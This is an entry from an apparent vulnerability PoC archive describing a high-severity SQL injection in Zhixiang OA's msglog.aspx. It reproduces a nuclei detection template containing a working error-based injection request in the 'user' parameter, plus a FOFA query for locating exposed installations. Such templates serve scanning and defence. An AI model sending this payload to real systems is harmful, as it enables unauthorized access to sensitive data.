---
title: 'zhixiang-oa-msglog-sqli: Zhixiang OA msglog.aspx - SQL injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Zhixiang OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zhixiang-oa-msglog-sqli.yaml
biupoc_url: https://poc.biu.life/ti/KyHJNtBIWMN3QnlDDvr-kLA_YytRzfJh2BLZCmmIQPs2kc07Pdbt7-_AnJjK0HFM0ayLBdWzY9AuRulqV87yCLx4mu5LMAqkfFvKbunK
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zhixiang-oa-msglog-sqli.yaml
- https://s4e.io/tools/zhixiang-oa-sql-injection
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://mygit.osfipin.com/release/121573780
---

# zhixiang-oa-msglog-sqli: Zhixiang OA msglog.aspx - SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KyHJNtBIWMN3QnlDDvr-kLA_YytRzfJh2BLZCmmIQPs2kc07Pdbt7-_AnJjK0HFM0ayLBdWzY9AuRulqV87yCLx4mu5LMAqkfFvKbunK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zhixiang OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the msglog.aspx file of Zhixiang OA. Attackers can obtain sensitive information through the vulnerability.

## PoC

```yaml
id: zhixiang-oa-msglog-sqli

info:
  name: Zhixiang OA msglog.aspx - SQL injection
  author: SleepingBag945
  severity: high
  description: There is a SQL injection vulnerability in the msglog.aspx file of Zhixiang OA. Attackers can obtain sensitive information through the vulnerability.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E7%BF%94OA/%E8%87%B4%E7%BF%94OA%20msglog.aspx%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E8%87%B4%E7%BF%94OA/%E8%87%B4%E7%BF%94OA%20msglog.aspx%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="致翔软件-致翔OA"
  tags: hongfan,oa,sqli,vuln

http:
  - raw:
      - |
        GET /mainpage/msglog.aspx?user=1%27%20and%201=convert(int,(select%20sys.fn_sqlvarbasetostr(HashBytes(%27MD5%27,%27127381%27))))-- HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 500'
          - 'contains(body, "43f845fa0c8aef9104f8e1b07625ecf8")'
          - 'contains(header, "text/html")'
        condition: and
# digest: 490a004630440220417d328babf1dc7ef3a901bef49e49fe773d35eb5a94b0eb716c83aa6df2fe8d02201ca21e149437761d5f60d0a3abaacf155c9274ff42d6e01d3eaf217ef5177202:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zhixiang-oa-msglog-sqli-zhixiang-oa-msglog-aspx-sql-injection.yaml`](../../pocs/2025/2025_zhixiang-oa-msglog-sqli-zhixiang-oa-msglog-aspx-sql-injection.yaml)


## 参考链接

- https://github.com/SleepingBag945/dddd/releases
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/zhixiang-oa-msglog-sqli.yaml
- https://s4e.io/tools/zhixiang-oa-sql-injection
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://mygit.osfipin.com/release/121573780
